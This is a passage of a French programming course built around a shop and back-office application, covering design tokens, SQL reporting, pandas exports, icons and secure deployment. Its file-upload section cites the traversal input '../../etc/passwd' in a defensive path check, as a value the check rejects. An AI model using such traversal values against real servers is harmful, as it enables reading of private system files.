2. Calcule le contraste de `#1f7a4d` sur `#e3f1e8`. Pourquoi est-ce juste au-dessus du minimum de 4,5:1, et que ferais-tu si on voulait du texte plus fin ?
3. **Analyse de données.** Combien de produits actifs n'ont aucune photo, par rayon ? C'est la liste de photos à prendre en priorité.

<details><summary>Correction de l'exercice 2</summary>

Luminances relatives : `#1f7a4d` ≈ 0,149 ; `#e3f1e8` ≈ 0,834. Contraste = (0,834 + 0,05) / (0,149 + 0,05) ≈ **4,56**. C'est suffisant pour du texte normal (AA), mais tout juste : pour un texte plus fin ou plus petit, on foncerait le vert (par exemple `#17603c`).
</details>

<details><summary>Correction de l'exercice 3</summary>

```sql
SELECT coalesce(r.nom, c.nom)        AS rayon,
       count(*)                      AS produits_sans_photo
FROM produits p
JOIN categories c      ON c.id = p.categorie_id
LEFT JOIN categories r ON r.id = c.parent_id
WHERE p.actif
  AND NOT EXISTS (SELECT 1 FROM images_produits i WHERE i.produit_id = p.id)
GROUP BY 1
ORDER BY 2 DESC;
```

`NOT EXISTS` est plus sûr qu'un `LEFT JOIN … IS NULL` quand un produit peut avoir plusieurs images : il ne multiplie pas les lignes.
</details>

---

# Intermède 2 — Changer de palette sans casser l'accessibilité (D-024)

Le fondateur a voulu ses quatre couleurs : brun `#2B1E17`, orange `#E4572E`, sable `#E8D8C3`, crème `#FBF6EE`. Changer les couleurs de **tout** le site (boutique, back-office, logo, factures) a pris peu de temps. Ce n'est pas un hasard : c'est le travail fait dès l'étape 0 qui le permet.

## 1. Les jetons de design : une seule source

Aucune couleur n'est écrite en dur dans les composants. Elles sont toutes déclarées une fois, dans `globals.css` :

```css
@theme {
  --color-brun: #2b1e17;      /* devient bg-brun, text-brun, border-brun… */
  --color-orange-700: #b93b15;
}
```

Changer la valeur d'un jeton change toutes les pages d'un coup. C'est la même idée qu'une **constante** en Python : on n'écrit pas `0.18` partout, on écrit `TAUX_TVA`.

## 2. Une couleur, une famille de nuances

L'orange du fondateur est trop clair pour porter du texte (3,42:1 sur crème, il faut 4,5). Plutôt que de le refuser, on lui crée une famille **de la même teinte** :

| Nuance | Rôle | Pourquoi |
|---|---|---|
| `orange` `#E4572E` | décor, icônes, logo | la couleur de la marque, là où elle n'a pas à être lue |
| `orange-700` `#B93B15` | boutons, liens | même teinte, plus sombre : 5,68:1 avec du blanc |
| `orange-clair` `#F28A63` | accent sur fond brun | plus clair : 6,60:1 sur le brun |

Pour trouver `orange-700`, on garde la **teinte** (H) et la **saturation** (S) et on baisse seulement la **luminosité** (L), avec le module `colorsys` de Python :

```python
import colorsys

def assombrir(hexa: str, luminosite: float) -> str:
    r, g, b = (int(hexa[i:i + 2], 16) / 255 for i in (1, 3, 5))
    h, _, s = colorsys.rgb_to_hls(r, g, b)       # attention : l'ordre est H, L, S
    r, g, b = colorsys.hls_to_rgb(h, luminosite, s)
    return "#" + "".join(f"{round(v * 255):02x}" for v in (r, g, b))

print(assombrir("#e4572e", 0.40))  # un orange plus sombre, de la même famille
```

## 3. Renommer sans se tromper : les expressions régulières

Les classes `bg-navy`, `text-bleu`… devaient devenir `bg-brun`, `text-orange-700`. Un simple « remplacer tout » aurait cassé des mots (`bleu` dans un commentaire, `navy` dans `navy-800`). On a utilisé deux outils des expressions régulières :

```python
import re

CORRESPONDANCE = {"navy-800": "brun-800", "navy": "brun", "bleu": "orange-700"}
# (?<=-)  : « précédé d'un tiret » (regard en arrière) -> seulement dans bg-navy, text-navy…
# (?![\w-]) : « pas suivi d'une lettre ou d'un tiret » -> navy ne mange pas navy-800
motif = re.compile(r"(?<=-)(" + "|".join(sorted(CORRESPONDANCE, key=len, reverse=True)) + r")(?![\w-])")
print(motif.sub(lambda m: CORRESPONDANCE[m.group(1)], "bg-navy hover:bg-navy-800 text-bleu"))
# bg-brun hover:bg-brun-800 text-orange-700
```

Le tri par longueur (`navy-800` avant `navy`) est une précaution de plus : dans une alternative `a|b`, l'expression essaie les possibilités dans l'ordre.

## 4. Pourquoi renommer, et pas seulement changer les valeurs ?

On aurait pu garder `--color-navy: #2b1e17`. Ça marche… mais le prochain développeur lit `bg-navy` et s'attend à du bleu marine. **Un nom qui ment est un bug en attente.**

## Exercices

1. Avec la fonction `contraste` de la leçon 0, vérifie trois lignes du tableau de DESIGN_SYSTEM.md §2.3 : brun sur crème, blanc sur `orange-700`, `orange-clair` sur brun.
2. Avec `assombrir`, cherche la luminosité **la plus haute** qui donne un orange lisible (≥ 4,5:1) avec du texte blanc. Compare avec `#B93B15`.
3. Pourquoi le vert `success` reste-t-il, alors que le fondateur n'a donné que quatre couleurs ? (Indice : D-024, point 6.)

<details><summary>Correction de l'exercice 2</summary>

```python
for pourcent in range(60, 20, -1):
    candidat = assombrir("#e4572e", pourcent / 100)
    if contraste("#ffffff", candidat) >= 4.5:
        print(pourcent, candidat, round(contraste("#ffffff", candidat), 2))
        break
```

On trouve un orange autour de 47 % de luminosité, juste au seuil (≈ 4,5:1). On a choisi un peu plus sombre (`#B93B15`, 5,68:1) pour garder une **marge** : un écran de téléphone en plein soleil, ou mal réglé, réduit le contraste réel.
</details>

<details><summary>Correction de l'exercice 3</summary>

Un état (« En stock », « Payé ») ne doit pas ressembler à une action ni à une erreur. L'orange est la couleur des boutons, et il est voisin du rouge d'erreur : un « En stock » orange serait ambigu. Le vert garde un sens que tout le monde comprend, et il évoque l'agriculture.
</details>


---

# Leçon 5 — Devis, dépenses et tableau de bord financier

**Ce qui a été construit :** l'équipe fait des **devis** (PDF, remise par ligne) qui deviennent des commandes quand le client accepte ; le comptable saisit les **dépenses** avec leur facture scannée et les **revenus divers** ; la page **Finances** calcule chiffre d'affaires, marge, résultat, créances et rotation du stock, comparés à la période précédente, avec un graphique sur 12 mois et des exports Excel et PDF. Décision D-025.

```bash
docker compose up --build          # installe pandas et openpyxl, applique la migration 0005
```

Ouvre <http://localhost:3000/admin/devis/nouveau>, fais un devis de deux produits avec 10 % de remise sur l'un, marque-le envoyé, puis « Transformer en commande ». Saisis ensuite une dépense de loyer avec une photo du reçu, et ouvre <http://localhost:3000/admin/finances>.

![Devis envoyé, prêt à être accepté](assets/etape-5/devis-envoye.png)

---

## 5.1 Un état qu'on calcule ne peut pas être faux

Un devis vaut 30 jours. Le jour 31, il est « expiré ». Deux façons de le savoir :

| Façon | Comment | Risque |
|---|---|---|
| Écrire l'état | Une tâche planifiée passe chaque nuit et écrit `statut = 'expire'` | La tâche ne tourne pas (serveur redémarré, erreur) : le devis reste « envoyé » et le client l'accepte au vieux prix |
| **Calculer l'état** | On garde la date ; à l'affichage, `brouillon` ou `envoye` + date passée = « expiré » | Aucun : la réponse est juste à la seconde près |

```python
def statut_effectif(self, aujourd_hui: date) -> str:
    if self.statut in ("brouillon", "envoye") and self.valide_jusqu_au < aujourd_hui:
        return "expire"
    return self.statut
```

Le même raisonnement explique pourquoi les **KPI ne sont stockés nulle part** : un total recalculé à partir des lignes de commande ne peut pas être en désaccord avec elles. Une table « totaux du mois » devrait être mise à jour à chaque vente, chaque annulation, chaque remboursement… et un oubli suffit pour qu'elle mente.

> Règle : **ne stocke une information que si tu ne peux pas la recalculer** (ou si la recalculer coûte vraiment trop cher). Une facture, elle, se stocke : elle doit rester identique même si le catalogue change.

## 5.2 Le résultat : pourquoi l'achat de marchandises n'est pas une charge

Exemple du mois (données de démonstration) :

```
Chiffre d'affaires HT          417 000   (ventes confirmées)
− Coût des ventes              265 000   (prix d'achat moyen des articles VENDUS)
= Marge brute                  152 000
+ Revenus divers                50 000   (subvention)
− Charges                      150 000   (loyer… mais PAS les achats de marchandises)
= Résultat                      52 000
```

Le même mois, EM2D a payé 260 000 FCFA à son grossiste pour remplir le stock. Si on retirait aussi ces 260 000, on compterait la marchandise **deux fois** : une fois à l'achat, une fois dans le coût des ventes. Pire : les routeurs encore en rayon n'ont rien coûté au résultat tant qu'ils ne sont pas vendus, ils sont dans la **valeur du stock**.

D'où le drapeau `charge` sur la catégorie de dépense : « Achats de marchandises » a `charge = false`. La dépense est bien enregistrée (la trésorerie a baissé, la pièce est jointe), mais elle reste hors du résultat.

> **Trésorerie ≠ résultat.** La trésorerie dit « combien d'argent il y a dans la caisse » ; le résultat dit « est-ce que l'activité gagne de l'argent ». Une entreprise peut avoir un bon résultat et une caisse vide (clients qui ne paient pas : ce sont les **créances**).

## 5.3 Les KPI en SQL : `FILTER`, `generate_series`, `AT TIME ZONE`

**Compter plusieurs choses en une seule lecture** avec `FILTER` :

```sql
SELECT count(*) FILTER (WHERE stock_actuel = 0)                        AS ruptures,
       count(*) FILTER (WHERE stock_actuel > 0 AND stock_actuel <= seuil_alerte) AS stock_bas
FROM produits WHERE actif;
```

Sans `FILTER`, il faudrait deux requêtes, ou `sum(CASE WHEN … THEN 1 ELSE 0 END)`, moins lisible.

**Un mois sans vente doit valoir 0, pas disparaître.** `GROUP BY` ne produit que les mois qui ont des lignes : le graphique sauterait de mars à juin. On fabrique d'abord la liste des 12 mois, puis on y accroche les chiffres :

```sql
WITH mois AS (
    SELECT generate_series(:premier, :dernier, interval '1 month')::date AS mois
)
SELECT m.mois, coalesce(v.ca_ht, 0) AS ca_ht
FROM mois m LEFT JOIN v_ventes_mensuelles v ON v.mois = m.mois
ORDER BY m.mois;
```

**Le bon jour.** Les dates sont stockées en UTC. Un paiement reçu le 31 décembre à 23 h 30 à Dakar est le 31 en UTC (Dakar est à UTC+0)… mais le serveur de production pourrait être réglé sur Paris, où il serait déjà le 1er janvier. `(recu_le AT TIME ZONE 'Africa/Dakar')::date` donne toujours le jour **à Dakar**, quel que soit le réglage du serveur.

**Comparer à quoi ?** Du 1er au 17 décembre (17 jours) se compare au 14-30 novembre (17 jours), pas au mois de novembre entier : sinon la comparaison est biaisée en défaveur de la période en cours.

## 5.4 pandas : du SQL à un vrai fichier Excel

```python
import pandas as pd
from io import BytesIO

ventes = pd.read_sql(text(requete), db.connection(), params={"debut": debut, "fin": fin})

tampon = BytesIO()                                  # un « fichier » en mémoire
with pd.ExcelWriter(tampon, engine="openpyxl") as classeur:
    ventes.to_excel(classeur, sheet_name="Ventes", index=False)
    feuille = classeur.sheets["Ventes"]
    feuille.freeze_panes = "A2"                     # l'en-tête reste visible
    feuille.auto_filter.ref = feuille.dimensions    # flèches de filtre
    for cellule in feuille["D"][1:]:
        cellule.number_format = '#,##0 "FCFA"'      # format d'affichage, la valeur reste un nombre
return tampon.getvalue()
```

Trois idées à retenir :
- `read_sql` transforme le résultat d'une requête en **DataFrame** (un tableau avec des colonnes nommées et typées).
- `BytesIO` évite d'écrire un fichier temporaire sur le disque : le rapport part directement dans la réponse HTTP.
- `number_format` change l'**affichage**, pas la valeur : le comptable peut toujours faire `=SOMME(D2:D40)` dans Excel. Si on écrivait le texte « 65 000 FCFA », la cellule ne serait plus un nombre.

## 5.5 Un fichier privé n'est pas une photo produit

Les photos produits sont publiques : `/media/produits/…`. Une facture d'électricité ou une fiche de paie ne doit **jamais** l'être. Quatre protections :

1. **Rangée ailleurs** (`DOSSIER_PIECES`), en dehors de ce que le serveur publie.
2. **Type vérifié dans les premiers octets** : un PDF commence par `%PDF-`, un PNG par `\x89PNG`. L'extension du nom (`facture.pdf`) ne prouve rien.
3. **Nom aléatoire** (`uuid.uuid4().hex`) : impossible de deviner l'adresse d'une autre pièce.
4. **Lecture contrôlée** : l'API vérifie le rôle, puis que le chemin ne sort pas du dossier.

```python
racine = Path(dossier).resolve()
chemin = (racine / nom).resolve()          # « ../../etc/passwd » est résolu en /etc/passwd
if chemin.parent != racine:                 # … dont le parent n'est pas le dossier des pièces
    return None
```

Le navigateur n'a pas le jeton (il est dans un cookie `httpOnly`, D-016) : c'est Next.js qui demande le fichier à l'API et le **relaie** (`relayerFichier`), avec `X-Content-Type-Options: nosniff` pour que le navigateur n'essaie pas d'exécuter un faux PDF comme une page web.

## 5.6 Un graphique qu'on peut croire

Le graphique des 12 mois est dessiné en SVG par React, sans bibliothèque. Quelques règles (DESIGN_SYSTEM.md §10) :
- **Une seule échelle.** CA et marge sont deux montants en FCFA : même axe. Deux axes verticaux inventent des corrélations.
- **Les couleurs se calculent.** Un script a vérifié que l'orange et le caramel restent distincts pour un daltonien (écart ΔE 11). Le brun du texte a échoué : trop sombre, il se confond avec les axes.
- **Rien n'est réservé à la souris** : survol **et** clavier (Tab) affichent l'infobulle, et un tableau des données est sous le graphique.

![Graphique des 12 derniers mois](assets/etape-5/graphique-survol.png)

## Exercices

1. **SQL.** Dans `psql`, écris la requête qui répartit les créances (`v_creances`) en tranches 0-30, 31-60, 61-90, plus de 90 jours, avec le nombre et le montant restant de chaque tranche.
2. **SQL.** Calcule le panier moyen HT du mois en cours (CA HT ÷ nombre de commandes confirmées). Que renvoie ta requête s'il n'y a aucune commande ? Corrige-la pour renvoyer 0.
3. **Calcul.** Le stock vaut 7 319 000 FCFA. Sur 17 jours, le coût des ventes est de 265 000 FCFA. Calcule la rotation annuelle et la couverture en jours. Qu'en penses-tu pour une boutique d'informatique ?
4. **pandas.** À partir d'un DataFrame `ventes` (colonnes `rayon`, `mois`, `ca_ht`), fabrique un tableau croisé : une ligne par rayon, une colonne par mois, total en bas.
5. **Réflexion.** Pourquoi le chiffre d'affaires est-il daté à la **confirmation** de la commande, et les encaissements à la **réception** du paiement ? Donne un exemple où les deux tombent dans des mois différents.

<details><summary>Correction de l'exercice 1</summary>

```sql
SELECT CASE
         WHEN current_date - (livree_le AT TIME ZONE 'Africa/Dakar')::date <= 30 THEN '0-30'
         WHEN current_date - (livree_le AT TIME ZONE 'Africa/Dakar')::date <= 60 THEN '31-60'
         WHEN current_date - (livree_le AT TIME ZONE 'Africa/Dakar')::date <= 90 THEN '61-90'
         ELSE 'plus-90'
       END AS tranche,
       count(*)   AS nombre,
       sum(reste) AS montant
FROM v_creances
GROUP BY 1
ORDER BY 1;
```

Soustraire deux `date` donne un nombre de **jours** (un entier). Remarque : une tranche vide n'apparaît pas ; l'API la rajoute avec 0 (`erp/indicateurs.py`), pour que les quatre barres soient toujours là.
</details>

<details><summary>Correction de l'exercice 2</summary>

```sql
SELECT coalesce(sum(l.total_ht) / nullif(count(DISTINCT c.id), 0), 0) AS panier_moyen
FROM commandes c JOIN lignes_commande l ON l.commande_id = c.id
WHERE c.statut <> 'annulee'
  AND (c.confirmee_le AT TIME ZONE 'Africa/Dakar')::date >= date_trunc('month', current_date);
```

Sans commande, `sum` vaut `NULL` et `count` vaut 0. `nullif(x, 0)` transforme le 0 en `NULL`, ce qui évite l'erreur « division par zéro » ; `coalesce(…, 0)` remplace le `NULL` final par 0.
</details>

<details><summary>Correction de l'exercice 3</summary>

Coût des ventes par jour : 265 000 ÷ 17 ≈ 15 588. Sur un an : × 365 ≈ 5 690 000.
Rotation : 5 690 000 ÷ 7 319 000 ≈ **0,8 fois par an**. Couverture : 7 319 000 ÷ 15 588 ≈ **470 jours**.

Le stock couvre plus d'un an de ventes : beaucoup d'argent immobilisé, et du matériel informatique qui se démode. Une boutique d'informatique vise plutôt 4 à 8 rotations par an (1 à 3 mois de stock). Attention : ce sont des données de démonstration (stock initial généreux, peu de ventes).
</details>

<details><summary>Correction de l'exercice 4</summary>

```python
croise = ventes.pivot_table(index="rayon", columns="mois", values="ca_ht",
                            aggfunc="sum", fill_value=0, margins=True, margins_name="Total")
```

`fill_value=0` : un rayon sans vente un mois donné affiche 0 au lieu de `NaN`. `margins=True` ajoute la ligne **et** la colonne « Total ».
</details>

<details><summary>Correction de l'exercice 5</summary>

Le CA mesure l'**activité** (la vente est décidée et le stock sort à la confirmation, D-022) ; les encaissements mesurent l'**argent reçu**. Exemple : une entreprise commande 10 onduleurs le 28 novembre (CA de novembre), est livrée le 2 décembre et paie par virement le 15 décembre (encaissement de décembre). Entre les deux dates, la somme est une **créance** dès la livraison.
</details>

---

# Intermède 3 — Des icônes cohérentes avec Lucide (D-026)

Le fondateur a remarqué que les icônes du site ne se ressemblaient pas, et demandé celles de shadcn/ui. Bonne nouvelle : **shadcn/ui n'a pas ses propres icônes**, il utilise **Lucide** (c'est écrit dans `components.json` : `"iconLibrary": "lucide"`). Le problème n'était donc pas la bibliothèque, mais l'**organisation** : des caractères (`←`, `⚠`, `✓`, `▲`) à certains endroits, des icônes importées écran par écran à d'autres.

## 1. Pourquoi un caractère n'est pas une icône

`⚠` est une lettre d'une police. Son dessin dépend du téléphone (Android l'affiche parfois en émoji jaune), sa taille suit le texte, et on ne choisit ni son épaisseur ni sa couleur exacte. Une icône Lucide est un **SVG** : même dessin partout, trait réglable, couleur héritée du texte (`currentColor`).

## 2. Un dictionnaire : une notion = une icône

Au lieu d'écrire `import { Trash2 } from "lucide-react"` dans chaque écran, on nomme les icônes **par leur sens**, une seule fois :

```ts
// src/lib/icones.ts (extrait)
import { FilePen, Plus, Trash2, type LucideIcon } from "lucide-react";

export const ICONES = {
  ajouter: Plus,
  supprimer: Trash2,
  brouillon: FilePen,
} as const satisfies Record<string, LucideIcon>;
```

C'est la même idée que les **jetons de couleur** (intermède 2) ou une constante `TAUX_TVA` en Python : si on décide demain que « supprimer » se dessine avec une croix, on change **une ligne**, et tout le site suit.

Deux mots-clés de TypeScript travaillent ensemble :

- **`satisfies Record<string, LucideIcon>`** vérifie que chaque valeur est bien une icône Lucide (une faute de frappe est refusée à la compilation), **sans** élargir le type : TypeScript se souvient des clés exactes (`ajouter`, `supprimer`…).
- **`as const`** fige l'objet : ses clés ne peuvent pas changer.

Résultat : `ICONES.suprimer` (une seule lettre oubliée) est une **erreur de compilation**, pas une icône vide découverte par un client.

Pour les statuts, c'est encore plus utile :

```ts
export const ICONES_STATUT_DEVIS = {
  brouillon: FilePen, envoye: Send, accepte: CircleCheck, refuse: CircleX, expire: Hourglass,
} as const satisfies Record<StatutDevis, LucideIcon>;
```

Si on ajoute un statut au type `StatutDevis`, TypeScript signale aussitôt qu'il lui manque une icône.

## 3. Afficher une icône rangée dans un objet

En JSX, un nom qui commence par une majuscule est un composant. `ICONES.ajouter` est un composant… et JSX accepte aussi un **nom avec un point** :

```tsx
<Button>
  <ICONES.ajouter data-icon="inline-start" aria-hidden />
  Nouveau devis
</Button>
```

Pour une table indexée par une variable, il faut d'abord la ranger dans une variable **à majuscule** (sinon JSX croit à une balise HTML) :

```tsx
const Icone = ICONES_STATUT_DEVIS[statut];
return <span><Icone aria-hidden /> {LIBELLES[statut]}</span>;
```

`aria-hidden` : le mot « Brouillon » est déjà lu par le lecteur d'écran ; l'icône est décorative. Et l'inverse est la règle d'or : **un état n'est jamais dit par la couleur ou l'icône seule**.

## 4. Le menu actif : `usePathname` et `<Suspense>`

Pour mettre en évidence « Devis » quand on est sur `/admin/devis/3`, il faut connaître l'adresse. `usePathname()` la donne, mais seulement **dans le navigateur** : le composant `lien-menu.tsx` est donc un composant client (`"use client"`).

```tsx
const chemin = usePathname();
const actif = href === "/admin" ? chemin === "/admin" : chemin === href || chemin.startsWith(`${href}/`);
```

Piège rencontré : avec **cacheComponents**, Next.js pré-calcule la page sans connaître l'URL. Lire l'URL hors d'un `<Suspense>` bloque ce pré-rendu, et Next.js l'a signalé par une erreur. On a donc deux versions du lien : `LienMenu` (lit l'URL) dans le `<Suspense>`, et `LienMenuStatique` (aucune rubrique active) dans son **repli** (`fallback`), affiché le temps que la page arrive.

## 5. Sur téléphone : amener la rubrique active à l'écran

Sur téléphone, le menu devient une bande horizontale qui défile. Sur « Fournisseurs », la rubrique active était… hors de l'écran. Deux crochets de React règlent ça :

```tsx
const lien = useRef<HTMLAnchorElement>(null);   // une référence vers la vraie balise <a>
useEffect(() => {
  if (actif) lien.current?.scrollIntoView({ block: "nearest", inline: "center" });
}, [actif]);
```

`useRef` donne accès à l'élément du DOM ; `useEffect` s'exécute **après** l'affichage (le lien existe alors) ; `inline: "center"` centre horizontalement, `block: "nearest"` évite de faire défiler la page verticalement.

## Exercices

1. Dans `icones.ts`, remplace l'icône de `supprimer` par `X`. Combien de fichiers as-tu modifiés ? Remets `Trash2`.
2. Écris `ICONES.suprimer` dans une page et lance `npx tsc --noEmit`. Lis le message d'erreur. Que se passerait-il sans `satisfies` et `as const`, avec un simple `Record<string, LucideIcon>` ?
3. Pourquoi `Icone = ICONES_STATUT_DEVIS[statut]` doit-il commencer par une majuscule ?
4. Pourquoi la rubrique « Tableau de bord » (`/admin`) ne teste-t-elle pas `startsWith` comme les autres ?
5. L'icône d'Achats était `PackageCheck`, et celle de Produits `Package`. Pourquoi l'a-t-on changée ?

<details><summary>Correction de l'exercice 1</summary>

Un seul : `src/lib/icones.ts`. Tous les boutons « Supprimer » (dépenses, revenus…) changent ensemble. C'est tout l'intérêt du dictionnaire.
</details>

<details><summary>Correction de l'exercice 2</summary>

TypeScript répond que la propriété `suprimer` n'existe pas et propose `supprimer`. Avec un type `Record<string, LucideIcon>` (annotation au lieu de `satisfies`), **toute** clé serait acceptée : `ICONES.suprimer` aurait le type `LucideIcon`, la compilation passerait, et la page planterait à l'affichage (`undefined` n'est pas un composant).
</details>

<details><summary>Correction de l'exercice 3</summary>

JSX traite un nom en minuscules comme une balise HTML : `<icone />` produirait une balise inconnue `<icone>` dans la page. Avec une majuscule, `<Icone />` appelle le composant rangé dans la variable.
</details>

<details><summary>Correction de l'exercice 4</summary>

Toutes les adresses du back-office commencent par `/admin` : avec `startsWith`, « Tableau de bord » serait actif sur toutes les pages, en plus de la vraie rubrique. On le compare donc à l'égalité stricte.
</details>

<details><summary>Correction de l'exercice 5</summary>

Les deux rubriques sont voisines dans le menu et les deux dessins (une boîte, une boîte cochée) se ressemblent trop à 20 px. Une icône sert à **reconnaître** une rubrique d'un coup d'œil : deux icônes voisines doivent être nettement différentes. `ClipboardList` (une liste sur un porte-bloc) évoque le bon de commande.
</details>

---

# Leçon 6 — Mettre en ligne et protéger les données

L'étape 6 ne crée aucun écran. Elle répond à deux questions : **comment le site devient-il joignable par tout le monde, sans être attaquable par tout le monde ?** et **que se passe-t-il le jour où le serveur disparaît ?** Le guide pratique est [DEPLOIEMENT.md](DEPLOIEMENT.md), la décision D-027.

## 6.1 Développement et production : la même application, deux réglages

| | Développement | Production |
|---|---|---|
| But | modifier vite | ne jamais tomber, ne rien laisser fuir |
| Code | monté depuis ton PC | **copié** dans l'image (figé) |
| Rechargement à chaud | oui | non (il surveille des fichiers : inutile et coûteux) |
| Ports ouverts | 3000, 8000, 5432 | 80 et 443, sur Caddy seul |
| Secrets | valeurs par défaut | obligatoires, sinon refus de démarrer |

Un seul `Dockerfile` sert aux deux, grâce aux **étapes nommées** (*multi-stage build*) :

```dockerfile
FROM python:3.13-slim AS base        # commun : Python + dépendances de production
RUN pip install -r requirements.txt

FROM base AS prod                    # ajoute le code, rien d'autre
COPY . .
CMD ["sh", "-c", "alembic upgrade head && exec uvicorn app.main:app --workers 2"]

FROM base AS dev                     # ajoute pytest, ruff… et --reload
RUN pip install -r requirements-dev.txt
```

`docker-compose.yml` choisit `target: dev`, `docker-compose.prod.yml` choisit `target: prod`. L'image de production ne contient ni pytest ni ruff : moins de code, moins de failles possibles. Côté Next.js, l'étape `construction` fait `next build`, et l'image finale ne garde que le dossier `standalone` (le serveur et les seuls modules utilisés) : 87 Mo au lieu de plusieurs centaines.

**`exec`** dans la commande : le shell se *remplace* par uvicorn. Sans lui, c'est le shell qui reçoit le signal d'arrêt de Docker, et uvicorn est tué brutalement 10 secondes plus tard.

## 6.2 HTTPS et le reverse proxy

Un **reverse proxy** est le seul guichet ouvert sur Internet : il reçoit toutes les requêtes et les transmet au bon service. Caddy fait en plus trois choses que l'on ferait mal à la main :

1. **Il obtient le certificat HTTPS** auprès de Let's Encrypt (gratuit) : Let's Encrypt lui demande de prouver qu'il contrôle le domaine en répondant à une adresse précise sur le port 80. D'où la règle : **le DNS doit pointer vers le serveur avant le premier démarrage**.
2. **Il le renouvelle** tout seul (un certificat Let's Encrypt dure 90 jours).
3. **Il redirige HTTP vers HTTPS** et envoie `Strict-Transport-Security` : pendant un an, le navigateur refusera de parler au site en clair, même si quelqu'un tape `http://`.

```caddyfile
{$DOMAINE} {
	handle_path /media/* {        # les photos : directement depuis le disque
		root * /srv/media
		file_server
	}
	handle {                      # tout le reste : Next.js
		reverse_proxy frontend:3000
	}
}
```

## 6.3 Réduire la surface d'attaque

Un attaquant ne peut viser que ce qu'il peut joindre. En production, **seul Caddy a des ports** ; et les services sont sur deux réseaux Docker :

```
Internet ──443──> caddy ──(public)──> frontend ──(interne)──> backend ──> db, redis
```

Le réseau `interne` est déclaré `internal: true` : ni entrée ni sortie vers Internet. Caddy n'est même pas branché dessus, il ne peut pas parler à la base. Et l'API n'est pas publiée du tout : vue de l'extérieur, `https://domaine/api/sante` répond **404**. C'est possible parce que, depuis l'étape 1, le navigateur ne parle jamais à l'API : tout passe par les Server Actions de Next.js.

**La vraie adresse du visiteur.** Le limiteur anti-abus compte les requêtes par adresse IP (leçon 1). Derrière Caddy puis Next.js, l'API ne voit que l'adresse de Next.js. Caddy ajoute donc `X-Forwarded-For: <adresse réelle>`. Et si un visiteur envoie lui-même un faux `X-Forwarded-For: 6.6.6.6` pour échapper au limiteur ? On l'a testé : Caddy **remplace** l'en-tête par l'adresse qu'il a vraiment vue.

## 6.4 Une build qui ne dépend pas de l'API (et ton erreur `TimeoutError`)

Tu as vu cette erreur en local :

```
Runtime TimeoutError: The operation was aborted due to timeout
    at lireJson (src/lib/api.ts:42:19)
```

L'API n'a pas répondu en 5 secondes (elle démarrait, ou elle était occupée), `lireJson` a levé une exception… et **toute la page** est tombée, même `/contact`, qui n'a pas besoin du catalogue. Le menu des catégories, dans l'en-tête, lisait l'API sans filet.

Le même défaut empêchait de construire l'image Docker : avec `cacheComponents`, `next build` **pré-calcule** les morceaux mis en cache, donc appelle l'API… qui n'existe pas pendant la construction d'une image.

Deux corrections :

```ts
// 1. Pendant la build : « ne calcule pas ça maintenant, attends une vraie visite »
async function attendreUneVisiteSiBuild() {
  if (process.env.NEXT_PHASE === PHASE_PRODUCTION_BUILD) await connection();
}

// 2. Pour le cadre du site : une liste vide plutôt qu'une page cassée
export async function lireCategoriesSiPossible(): Promise<Categorie[] | null> {
  try {
    return await lireCategories();
  } catch {
    return null;   // l'en-tête affiche seulement « Tous les produits »
  }
}
```

Le composant qui lit les catégories est mis sous `<Suspense>`, avec en repli une barre de la même hauteur : la page s'affiche tout de suite, et le menu arrive quand l'API répond. Pourquoi ne pas tout simplement mettre `return []` **dans** la fonction en cache ? Parce que le cache garderait cette liste vide plusieurs minutes, alors qu'une erreur, elle, n'est jamais mise en cache.

## 6.5 Sauvegarder sans créer une nouvelle fuite

Une sauvegarde, c'est **une copie complète des données** : clients, téléphones, chiffre d'affaires, factures fournisseurs. Volée, elle fait autant de dégâts que la base elle-même. D'où le **chiffrement asymétrique** avec age :

| Clé | Où | Permet de |
|---|---|---|
| publique `age1…` | sur le serveur (`.env`) | **chiffrer** |
| privée `AGE-SECRET-KEY-…` | hors du serveur (gestionnaire de mots de passe + clé USB) | **déchiffrer** |

Le serveur peut écrire des sauvegardes qu'il est incapable de relire. Un pirate qui prend le serveur ne lit pas les anciennes archives, et le fournisseur de stockage distant non plus.

La règle classique est **3-2-1** : 3 copies des données, sur 2 supports différents, dont 1 ailleurs. Ici : la base en service, l'archive sur le serveur, la copie chez un autre fournisseur. Et la copie se fait avec `rclone copy`, jamais `sync` : `sync` rend la destination identique à la source, donc si quelqu'un efface les archives du serveur, `sync` efface aussi les copies.

## 6.6 Une sauvegarde qui n'a jamais été relue n'existe pas

Beaucoup d'entreprises découvrent le jour de la panne que leurs sauvegardes étaient vides, incomplètes ou illisibles. Le script `tester_restauration.sh` le vérifie **avant** :

1. déchiffrer, puis vérifier les empreintes SHA-256 (un seul octet changé et tout est refusé) ;
2. restaurer dans une base **temporaire** (la production n'est pas touchée) ;
3. comparer au **manifeste** écrit au moment de la sauvegarde : version du schéma, nombre de lignes de chaque table, nombre de fichiers.

Un test doit aussi savoir **échouer** : on a vérifié qu'une mauvaise clé et une archive abîmée font échouer le test avec un message clair. Puis on a fait le vrai exercice : effacer **tous** les volumes de la production de test, repartir d'une base vide, restaurer, et retrouver le produit, sa photo et la pièce justificative.

## 6.7 Trois pièges de shell rencontrés

```sh
set -eu            # -e : s'arrêter à la première erreur ; -u : une variable vide est une erreur
umask 077          # fichiers créés en rw------- (sans ça, l'image les créait en rw-rw-rw-)
trap 'exit 0' TERM # répondre au signal d'arrêt de Docker
sleep 3600 &       # en arrière-plan…
wait $!            # …pour que le trap puisse interrompre l'attente
```

- **PID 1** : le premier processus d'un conteneur ignore les signaux qu'on ne lui a pas appris à traiter. Sans `trap`, `docker stop` attendait 10 secondes avant de tuer le planificateur ; avec, 122 ms.
- **Le zéro qui change tout** : dans `$(( 08 ))`, le shell lit « 08 » en **octal**, où le chiffre 8 n'existe pas, et plante. `expr "08" + 0` lit bien 8.
- **Lire avant de croire** : `shellcheck` analyse les scripts sans les lancer ; l'intégration continue le passe à chaque envoi.

## 6.8 L'intégration continue

À chaque envoi sur GitHub, `.github/workflows/ci.yml` lance quatre tâches **en parallèle** sur des machines neuves : tests du backend sur un vrai PostgreSQL, lint + types + build du frontend, construction des images de production avec validation du Caddyfile et du compose, shellcheck. Une machine neuve ne contient que le dépôt : si ça marche là-bas, ça ne dépend pas d'un réglage oublié sur ton PC. La règle de déploiement devient simple : **on ne met en ligne que ce qui est vert**.

**Preuve dès le premier passage.** Tout passait sur mon poste. Sur GitHub, deux tâches sur quatre ont échoué :

| Erreur sur la machine neuve | Pourquoi mon poste ne la voyait pas | Correction |
|---|---|---|
| `Cannot find name 'PageProps'` (65 fois) | Ces types sont **générés** par Next.js dans `.next/types` ; mon dossier `.next` existait déjà | `npx next typegen` avant `tsc` |
